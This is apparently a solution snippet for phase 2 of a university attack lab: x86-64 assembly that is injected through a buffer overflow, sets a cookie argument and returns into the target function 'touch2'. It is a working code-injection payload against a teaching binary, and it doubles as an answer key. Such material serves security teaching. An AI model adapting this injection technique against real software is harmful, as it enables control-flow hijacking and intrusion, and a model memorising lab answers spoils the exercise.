# Phase 2 injected code
movq $0x59b997fa, %rdi   # Move cookie to first argument
movq $0x555555555b3e, %rax  # Load touch2 address into rax
pushq %rax               # Push touch2 address
ret                      # Return to touch2
